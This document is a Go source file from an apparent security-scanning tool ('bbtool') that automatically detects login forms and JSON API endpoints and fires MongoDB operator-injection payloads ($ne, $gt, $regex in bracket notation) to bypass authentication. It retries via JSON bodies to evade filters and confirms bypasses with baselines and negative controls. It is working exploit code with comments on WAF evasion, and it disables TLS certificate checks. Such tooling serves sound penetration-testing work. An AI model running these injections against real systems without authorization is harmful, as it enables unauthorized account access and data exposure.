// Package nosqli implements two independent NoSQL-injection techniques.
//
// This file's own TestLoginBypass/TestAPIEndpoint try a classic, well-
// documented login-bypass shape: replacing the username/password field
// NAMES with bracket notation (username[$ne]=...) rather than injecting
// into their values. A framework that parses bracket/array-style form
// field names into nested objects (Express + qs/body-parser is the
// common real-world case, and PHP does this natively) will hand a
// backend a real {$ne: ...} MongoDB operator instead of the literal
// string a sanitized backend would see -- this only works if that
// structure then reaches a query unsanitized, which is exactly what
// this checks for. It has no equivalent against a strictly-typed
// String value (a GraphQL argument, or any backend that validates/
// types its input before parsing) -- see wherejs.go's own doc comment
// for the structurally different, MongoDB-$where-specific technique
// (TestWhereInjection/TestWhereInjectionAPIEndpoint/
// TestWhereInjectionWithFetcher) that closes that separate gap.
//
// Success is judged the same way the browser-driven login in
// authcrawl already judges it: whether the login form (a password
// input) is still present in the response. A deliberately-wrong-
// credentials baseline is captured first, so "the form disappeared"
// is only reported as a bypass when the operator-injected attempt
// disappears it and the wrong-credentials baseline did not.
//
// If the form-urlencoded pass doesn't confirm a bypass for ANY
// operator, TestLoginBypass automatically retries the identical
// operator-injection structure via a native JSON request body (see
// submitLoginJSON's own doc comment for why this -- not heavier
// percent-encoding -- is the real, distinct fallback worth trying: Go's
// own url.Values.Encode() already percent-encodes the bracket-notation
// field names on the wire for the plain technique, so there's no
// meaningful "more obfuscated" version of that SAME wire shape left to
// add; a genuinely different delivery encoding real vulnerable
// frameworks commonly also accept on the identical endpoint is what
// actually has a chance of reaching an unsanitized query past a filter
// tuned only for the form-urlencoded case).
package nosqli

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"strconv"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpproxy"
	"bbtool/internal/modules/apischema"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityInfo   = "info"
	SeverityLow    = "low"
	SeverityMedium = "medium"
	SeverityHigh   = "high"
)

// Finding is one observation or confirmed result from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// LoginForm is a detected login form worth testing.
type LoginForm struct {
	PageURL, ActionURL, Method, UsernameField, PasswordField string
	Hidden                                                   map[string]string
}

// usernameFieldNeedles are substrings looked for (case-insensitively)
// in an input's name to recognize it as the username/email field
// alongside a password field.
var usernameFieldNeedles = []string{"email", "username", "user", "login", "uid"}

// DetectLoginForm finds the first form on the page with both a
// password input and a plausible username/email input.
func DetectLoginForm(pageURL, body string) (LoginForm, bool) {
	for _, form := range htmlform.Parse(body) {
		pwFields := form.InputsOfType("password")
		if len(pwFields) == 0 {
			continue
		}
		var userField string
		for _, in := range form.Inputs {
			lname := strings.ToLower(in.Name)
			for _, needle := range usernameFieldNeedles {
				if strings.Contains(lname, needle) {
					userField = in.Name
					break
				}
			}
			if userField != "" {
				break
			}
		}
		if userField == "" {
			continue
		}
		actionURL, err := form.ResolveAction(pageURL)
		if err != nil {
			continue
		}
		method := strings.ToUpper(strings.TrimSpace(form.Method))
		if method == "" {
			method = http.MethodPost
		}
		hidden := map[string]string{}
		for _, in := range form.InputsOfType("hidden") {
			hidden[in.Name] = in.Value
		}
		// See htmlform.Form.SubmitFieldValue's own doc comment: a login
		// form gated behind a named submit button (`isset($_POST['Login']))`,
		// an extremely common real-world pattern) never runs its handler
		// at all without this -- every auth-bypass attempt below would
		// otherwise reach the action URL but silently no-op, indistinguishable
		// from a genuinely failed bypass.
		if name, value, ok := form.SubmitFieldValue(); ok {
			hidden[name] = value
		}
		return LoginForm{PageURL: pageURL, ActionURL: actionURL, Method: method, UsernameField: userField, PasswordField: pwFields[0].Name, Hidden: hidden}, true
	}
	return LoginForm{}, false
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	// Jar is required, not optional -- see sqliauthbypass's identical
	// newClient doc comment (this package mirrors its exact structure):
	// without one, a genuinely successful bypass whose new session
	// arrives via Set-Cookie on the auto-followed redirect gets silently
	// dropped, so the next (now-anonymous) page this client lands on can
	// still show a login form and wrongly read as "the bypass didn't
	// work."
	jar, _ := cookiejar.New(nil)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		Jar:       jar,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

type submitResult struct {
	status     int
	body       string
	rawRequest string
}

func submitLogin(ctx context.Context, client *http.Client, form LoginForm, fields map[string]string) (submitResult, error) {
	data := url.Values{}
	for k, v := range form.Hidden {
		data.Set(k, v)
	}
	for k, v := range fields {
		data.Set(k, v)
	}
	req, err := http.NewRequestWithContext(ctx, form.Method, form.ActionURL, strings.NewReader(data.Encode()))
	if err != nil {
		return submitResult{}, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := client.Do(req)
	if err != nil {
		return submitResult{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	return submitResult{status: resp.StatusCode, body: string(body), rawRequest: rawreq.Capture(req)}, nil
}

// submitFunc abstracts how field->value pairs get sent to the login
// endpoint -- runOperatorPass (below) always builds the same
// "field[operator]"-keyed map regardless of which submitFunc it's
// given; each implementation decides how to put that on the wire.
type submitFunc func(ctx context.Context, client *http.Client, form LoginForm, fields map[string]string) (submitResult, error)

// submitLoginJSON is submitLogin's native-JSON-body counterpart -- a
// real, distinct delivery encoding for the identical bracket-notation
// operator-injection structure, not just a different escaping of the
// same bytes. Confirmed directly (not assumed): Go's own
// url.Values.Encode(), which submitLogin already uses, percent-encodes
// "email[$ne]" as "email%5B%24ne%5D" on the wire -- so a raw-body
// filter matching the literal, unencoded "[$ne]" text is already
// defeated by the plain form-urlencoded technique, and there is no
// more-obfuscated version of that SAME wire shape worth adding as a
// fallback. What IS a real, additional bypass surface: the same
// frameworks that parse bracket-notation form fields into nested
// objects (Express + body-parser/qs is the canonical real-world case)
// commonly ALSO accept a native JSON body on the identical endpoint
// (express.json() is routinely registered alongside
// express.urlencoded() so one route handles both content types) -- a
// WAF/validation rule written and tested against the form-urlencoded
// shape specifically often never inspects a JSON body's structure the
// same way, so submitting the identical {"field": {"$ne": ...}}
// structure as real JSON is a genuinely different delivery path past
// it, not merely a re-encoding of the one already tried.
//
// Each key in fields is either a plain field name (the baseline/
// control's real-looking credentials) or "field[operator]" bracket
// notation (parsed back into a nested {"field": {"operator": value}}
// object here) -- the exact same key shape runOperatorPass already
// builds for submitLogin, so no caller-side changes are needed to
// support this second encoding.
// buildNestedJSONBody turns base (the request's other, unmodified
// fields) plus overrides (a flat map whose keys are either a plain
// field name or bracket-notation "field[operator]") into the nested
// JSON structure a real bracket-notation-aware parser (Express + qs/
// body-parser is the canonical real-world case, same as this package's
// own doc comment) would build from those same wire field names --
// shared by submitLoginJSON and TestAPIEndpoint so neither can drift
// from the other's encoding.
func buildNestedJSONBody(base map[string]string, overrides map[string]string) map[string]any {
	body := map[string]any{}
	for k, v := range base {
		body[k] = v
	}
	for k, v := range overrides {
		field, op, isOperator := strings.Cut(k, "[")
		if !isOperator {
			body[k] = v
			continue
		}
		op = strings.TrimSuffix(op, "]")
		nested, _ := body[field].(map[string]string)
		if nested == nil {
			nested = map[string]string{}
		}
		nested[op] = v
		body[field] = nested
	}
	return body
}

func submitLoginJSON(ctx context.Context, client *http.Client, form LoginForm, fields map[string]string) (submitResult, error) {
	body := buildNestedJSONBody(form.Hidden, fields)
	data, err := json.Marshal(body)
	if err != nil {
		return submitResult{}, err
	}
	req, err := http.NewRequestWithContext(ctx, form.Method, form.ActionURL, bytes.NewReader(data))
	if err != nil {
		return submitResult{}, err
	}
	req.Header.Set("Content-Type", "application/json")
	resp, err := client.Do(req)
	if err != nil {
		return submitResult{}, err
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	return submitResult{status: resp.StatusCode, body: string(respBody), rawRequest: rawreq.Capture(req)}, nil
}

func looksLikeLoginFormStillPresent(body string) bool {
	for _, f := range htmlform.Parse(body) {
		if f.HasInputType("password") {
			return true
		}
	}
	return false
}

// nosqliOperators are bracket-notation MongoDB operators tried as
// field names: $ne/$gt bypass an equality check outright ({field:
// {$ne: 'junk'}} matches any document whose field isn't literally
// "junk"); $regex with a catch-all pattern matches almost anything.
var nosqliOperators = []struct{ op, junkValue string }{
	{"$ne", "bbtool-nonexistent-value"},
	{"$gt", ""},
	{"$regex", "^.*"},
}

// nosqliControlOperator is a negative control: real bracket-notation
// syntax (so a parser that only mishandles bracket notation in general,
// rather than specifically understanding $ne/$gt/$regex as MongoDB
// operators, still gets exercised the same way), but not a real MongoDB
// operator -- so it can never actually alter query logic. If a
// framework's parser chokes on ANY unexpected nested field name (a
// panic recovered into a generic error page, say) that also makes the
// login form "disappear" with zero real NoSQL injection involved; a
// real bypass operator making the form disappear while this one
// doesn't is what actually distinguishes the two.
const nosqliControlOperator = "$bbtoolNotARealOperator"

// TestLoginBypass tries each bracket-notation operator injection
// against form (via runOperatorPass): Exploited=true only when the
// login form disappears for the injected attempt but not for a
// same-request wrong-credentials baseline NOR for
// nosqliControlOperator's negative control, AND the response status
// looks like a real page (not a 4xx/5xx error/WAF-block page that
// happens to lack a form). A clean rejection of an operator attempt --
// the common, correct case -- produces NO Finding at all, the same
// "only list when genuinely bypassed" rule this project's own
// forbiddenbypass.go/middlewarebypass.go Confirm functions already
// follow for the structurally identical 403/401-bypass case: a report
// full of "tried, not exploitable" rows for every operator a scan
// happens to try is noise a client-facing report shouldn't carry.
//
// If that form-urlencoded pass confirms nothing for any operator (and
// wasn't cut short by an apparent lockout, which a second encoding
// would just reproduce identically), the identical operator-injection
// structure is retried once via submitLoginJSON's native-JSON-body
// encoding -- see its own doc comment for why this specific fallback,
// not a more heavily percent-encoded form body, is the real, distinct
// bypass surface worth trying next.
func TestLoginBypass(ctx context.Context, form LoginForm, onAttempt func(string)) []Finding {
	client := newClient(ctx)

	out, anyExploited, lockedOut, err := runOperatorPass(ctx, client, form, submitLogin, "form-urlencoded", onAttempt)
	if err != nil {
		return []Finding{{
			Title:       "Could not test NoSQL injection login bypass",
			Severity:    SeverityInfo,
			Description: "Submitting a wrong-credentials baseline to " + form.ActionURL + " failed: " + err.Error(),
			URL:         form.ActionURL,
		}}
	}
	if anyExploited || lockedOut {
		return out
	}

	if onAttempt != nil {
		onAttempt("form-urlencoded NoSQL operator injection did not confirm a bypass at " + form.ActionURL +
			" -- retrying with a native JSON request body (a real, distinct delivery encoding many of the same vulnerable frameworks also accept)")
	}
	jsonOut, _, _, jerr := runOperatorPass(ctx, client, form, submitLoginJSON, "JSON body", onAttempt)
	if jerr != nil {
		// The JSON baseline itself failed to send (e.g. the endpoint
		// flatly rejects a JSON content-type) -- keep the form-
		// urlencoded pass's real results rather than losing them.
		return out
	}
	return append(out, jsonOut...)
}

// runOperatorPass runs the full baseline+control+per-operator sequence
// via submit (submitLogin's form-urlencoded encoding, or
// submitLoginJSON's native-JSON encoding) -- the ONE place that decides
// what counts as a confirmed bypass, shared by both encodings so
// neither pass can drift from the other's confirmation discipline.
// label is used only in finding titles/descriptions to say which
// encoding produced a given result. Returns lockedOut=true (and stops
// early) if a freshly re-checked negative control also makes the form
// disappear -- see the inline comment below for why that's checked
// fresh per candidate, not once up front.
func runOperatorPass(ctx context.Context, client *http.Client, form LoginForm, submit submitFunc, label string, onAttempt func(string)) (out []Finding, anyExploited, lockedOut bool, err error) {
	baseline, err := submit(ctx, client, form, map[string]string{
		form.UsernameField: "bbtool-nonexistent-user",
		form.PasswordField: "bbtool-wrong-password",
	})
	if err != nil {
		return nil, false, false, err
	}
	baselineHasForm := looksLikeLoginFormStillPresent(baseline.body)

	for _, op := range nosqliOperators {
		if onAttempt != nil {
			onAttempt("trying NoSQL operator injection (" + op.op + ", " + label + ") against " + form.ActionURL)
		}
		fields := map[string]string{
			form.UsernameField + "[" + op.op + "]": op.junkValue,
			form.PasswordField + "[" + op.op + "]": op.junkValue,
		}
		res, serr := submit(ctx, client, form, fields)
		if serr != nil {
			continue
		}
		resHasForm := looksLikeLoginFormStillPresent(res.body)

		evidence := form.UsernameField + "[" + op.op + "]=" + op.junkValue + "&" + form.PasswordField + "[" + op.op + "]=" + op.junkValue
		resLooksLikeRealPage := res.status >= 200 && res.status < 400
		if baselineHasForm && !resHasForm && resLooksLikeRealPage {
			// Re-verify the control FRESH, right now -- not the stale
			// pre-loop snapshot. bbtool itself sends a wrong-credentials
			// baseline, a control, and one attempt per nosqliOperators
			// entry against this SAME account in rapid sequence (often
			// right after sqliauthbypass already burned through several
			// failed logins against the same form); a real account-
			// lockout/rate-limit policy can trigger partway through,
			// making the form vanish for every remaining operator with
			// no real bypass at all. A control checked once, before the
			// loop started, would go stale the moment that happens and
			// misreport every remaining operator as a confirmed bypass --
			// the same false-positive shape found live in sqliauthbypass's
			// identical loop.
			control, cerr := submit(ctx, client, form, map[string]string{
				form.UsernameField + "[" + nosqliControlOperator + "]": "bbtool-control-value",
				form.PasswordField + "[" + nosqliControlOperator + "]": "bbtool-control-value",
			})
			if cerr != nil {
				// Neither a confirmed-bypass finding nor a lockout finding
				// can be trusted without a real fresh control result --
				// falling back to any stale value here would reintroduce
				// the exact false-positive risk this fresh recheck exists
				// to close, just gated on request failure instead of
				// design. Treat this operator as inconclusive and move on
				// rather than guess.
				continue
			}
			freshControlHasForm := looksLikeLoginFormStillPresent(control.body)
			if !freshControlHasForm {
				out = append(out, Finding{
					Title:    "Stopped testing NoSQL injection login bypass (" + label + ") -- form appears locked out or is blocking any bracket-notation field",
					Severity: SeverityInfo,
					Description: "After submitting " + evidence + " to " + form.ActionURL + " (" + label + "), a freshly re-checked negative-control operator with no real " +
						"MongoDB meaning ALSO made the login form disappear -- either an account-lockout/rate-limiting control triggered by bbtool's own " +
						"repeated failed-login attempts, or a parser/WAF block on any unexpected bracket-notation field name; either way, not a real " +
						"bypass. Testing further operators against this same account would produce the same false signal, so this form was not tested further.",
					Evidence: evidence,
					URL:      form.ActionURL, RawRequest: res.rawRequest,
				})
				return out, anyExploited, true, nil
			}
			out = append(out, Finding{
				Title:     "NoSQL injection login bypass (" + op.op + ", " + label + ")",
				Severity:  SeverityHigh,
				Exploited: true,
				Description: "Submitting " + evidence + " (bracket-notation MongoDB operator injection instead of normal field values, via " + label + ") to " + form.ActionURL +
					" made the login form disappear (status " + strconv.Itoa(res.status) + "), while a same-request wrong-credentials baseline (status " +
					strconv.Itoa(baseline.status) + ") still showed it, and a negative-control operator with the same bracket-notation shape but no real " +
					"MongoDB meaning, re-checked fresh immediately after this same operator, still showed it too -- this looks like the login was " +
					"bypassed without valid credentials, not a parser crash, WAF block, or lockout triggered by bbtool's own repeated attempts.",
				Evidence: evidence,
				URL:      form.ActionURL, RawRequest: res.rawRequest,
			})
			anyExploited = true
		} else if baselineHasForm && !resHasForm && !resLooksLikeRealPage {
			out = append(out, Finding{
				Title:    "Tried NoSQL injection login bypass (" + op.op + ", " + label + "); looks like parser/WAF noise, not a real bypass",
				Severity: SeverityInfo,
				Description: "Submitting " + evidence + " to " + form.ActionURL + " (" + label + ") made the login form disappear, but the response status (" +
					strconv.Itoa(res.status) + ") looks like an error/block page rather than a real one -- this isn't evidence of a real bypass.",
				Evidence: evidence,
				URL:      form.ActionURL, RawRequest: res.rawRequest,
			})
		}
		// No Finding for a plain rejection (the form is still there, or
		// disappeared identically to the wrong-credentials baseline) --
		// deliberately: up to 3 curated operators x 2 encodings x every
		// login form on the site would otherwise persist an Info "tried,
		// not exploitable" row for EVERY clean rejection, the common,
		// correct case. This project has a standing "only list when
		// genuinely bypassed" rule against exactly this noise class --
		// see sqliauthbypass.TestLoginBypass's and
		// forbiddenbypass.Confirm's identical fixes for the same
		// reasoning.
	}
	return out, anyExploited, false, nil
}

// maxAPIFieldsPerEndpoint caps how many JSON body fields of one
// documented endpoint get tested, matching every other TestAPIEndpoint
// in this project (ssti/ssrf/blindsqli/reflectedxss all use the same
// cap for the same reason -- bounding total requests against one
// endpoint).
const maxAPIFieldsPerEndpoint = 8

// looksLikeClientError reports whether status is an explicit 4xx --
// "no such record"/"not authorized"/"not found" in HTTP terms.
func looksLikeClientError(status int) bool { return status >= 400 && status < 500 }

// looksLikeAPISuccess reports whether status is a plain 2xx.
func looksLikeAPISuccess(status int) bool { return status >= 200 && status < 300 }

// TestAPIEndpoint tries the same bracket-notation NoSQL-operator
// injection TestLoginBypass already proves against login forms, but
// against a documented JSON API endpoint's own body fields instead --
// found during a Juice-Shop-pentest-report-driven coverage pass:
// TestLoginBypass only ever reaches a <form> with a password input, so
// a "find by email"/"look up user"/"admin search" JSON endpoint with no
// login form at all -- a PUT/PATCH/POST body field completely unrelated
// to authentication -- never gets this technique tried against it, even
// though the exact same bracket-notation-into-a-MongoDB-operator bug
// applies to any unsanitized query built from request input, not just a
// login check. Mirrors ssti.TestAPIEndpoint/blindsqli.TestAPIEndpoint/
// reflectedxss.TestAPIEndpoint/ssrf.TestAPIEndpoint's identical fix.
//
// A login form's bypass signal ("the password field disappeared") has
// no equivalent for an arbitrary API endpoint, so this uses a
// different, narrower confirmation instead of reusing
// looksLikeLoginFormStillPresent: a baseline sent with an obviously-
// nonexistent literal value must come back an explicit 4xx (401/403/
// 404 -- "no such record"/"not authorized"), the same bracket-notation
// shape with a fake, non-MongoDB operator (nosqliControlOperator) must
// ALSO still be 4xx when freshly re-checked (rules out a parser that
// simply chokes on any unexpected nested field name, independent of
// real NoSQL semantics -- the same control runOperatorPass already
// uses), and only a REAL operator ($ne/$gt/$regex) that flips the SAME
// request to a 2xx is reported.
//
// This is deliberately conservative: an endpoint that signals "no
// match" with a 200 and an empty body/array (rather than an explicit
// 4xx) produces no finding here at all, rather than guessing from
// body-content/length differences alone -- a fuzzy diff heuristic is
// exactly the false-positive shape this project's own standing "no
// false positives by design" rule has been burned by repeatedly (see
// e.g. the timing-check baseline-volatility bugs this codebase fixed
// four separate times). This trades away some coverage for a signal
// that can't be mistaken for a false positive.
func TestAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" || method == http.MethodGet {
		// A GET-method endpoint's query string has no bracket-notation
		// body-field equivalent here; this package doesn't yet test
		// query parameters at all (TestLoginBypass only ever targets a
		// <form>'s POST body), so there is nothing else to fall back to.
		return nil
	}
	// BaselineParams excludes a credential-shaped field (the logged-in
	// account's own email/password) from ever being chosen as the
	// injection target -- see ssti.TestAPIEndpoint's identical use of
	// this same function for why.
	_, bodyNames, _, baseline := apischema.BaselineParams(ep)
	if len(bodyNames) > maxAPIFieldsPerEndpoint {
		bodyNames = bodyNames[:maxAPIFieldsPerEndpoint]
	}
	if len(bodyNames) == 0 {
		return nil
	}

	sendJSON := func(overrideKey, value string) (submitResult, error) {
		body := buildNestedJSONBody(baseline, map[string]string{overrideKey: value})
		raw, jerr := json.Marshal(body)
		if jerr != nil {
			return submitResult{}, jerr
		}
		req, rerr := http.NewRequestWithContext(ctx, method, fullURL, bytes.NewReader(raw))
		if rerr != nil {
			return submitResult{}, rerr
		}
		req.Header.Set("Content-Type", "application/json")
		resp, derr := client.Do(req)
		if derr != nil {
			return submitResult{}, derr
		}
		defer resp.Body.Close()
		respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
		return submitResult{status: resp.StatusCode, body: string(respBody), rawRequest: rawreq.Capture(req)}, nil
	}

	var out []Finding
	for _, field := range bodyNames {
		if ctx.Err() != nil {
			return out
		}
		baselineRes, berr := sendJSON(field, "bbtool-nonexistent-value")
		if berr != nil || !looksLikeClientError(baselineRes.status) {
			// Either the request failed outright, or this endpoint
			// doesn't signal "no match" via an explicit 4xx at all --
			// see this func's own doc comment for why that's a hard
			// stop here rather than falling back to a fuzzier body-diff
			// heuristic.
			continue
		}

		if onAttempt != nil {
			onAttempt(fmt.Sprintf("JSON field %s returned %d for an obviously-nonexistent value -- trying NoSQL operator injection at %s", field, baselineRes.status, fullURL))
		}

		for _, op := range nosqliOperators {
			if ctx.Err() != nil {
				return out
			}
			res, serr := sendJSON(field+"["+op.op+"]", op.junkValue)
			if serr != nil || !looksLikeAPISuccess(res.status) {
				continue
			}
			// Re-verify the control FRESH, right now -- not a stale
			// pre-loop snapshot -- same reasoning as runOperatorPass's
			// own fresh-control recheck: a rate-limit/WAF state change
			// triggered partway through this field's own attempts would
			// otherwise misattribute an unrelated status-code flip to a
			// real NoSQL bypass.
			control, cerr := sendJSON(field+"["+nosqliControlOperator+"]", "bbtool-control-value")
			if cerr != nil || looksLikeAPISuccess(control.status) {
				// Either couldn't get a fresh control at all, or the
				// control ALSO flipped to success -- a parser/endpoint
				// that accepts any bracket-notation field shape, not a
				// real MongoDB-operator-specific bypass; not reported.
				continue
			}
			evidence := field + "[" + op.op + "]=" + op.junkValue
			out = append(out, Finding{
				Title:     "NoSQL injection filter bypass via JSON field " + field,
				Severity:  SeverityHigh,
				Exploited: true,
				Description: fmt.Sprintf("Submitting %s (a bracket-notation MongoDB operator instead of a normal field value) to %s (%s) returned a "+
					"%d success response, while the identical request with an obviously-nonexistent literal value returned %d, and a freshly re-checked "+
					"negative-control operator with the same bracket-notation shape but no real MongoDB meaning still returned %d too -- this looks like "+
					"the query's filter was bypassed via unsanitized NoSQL operator injection, not a parser quirk or coincidental status change.",
					evidence, fullURL, method, res.status, baselineRes.status, control.status),
				Evidence: evidence,
				URL:      fullURL, RawRequest: res.rawRequest,
			})
			break
		}
	}
	return out
}
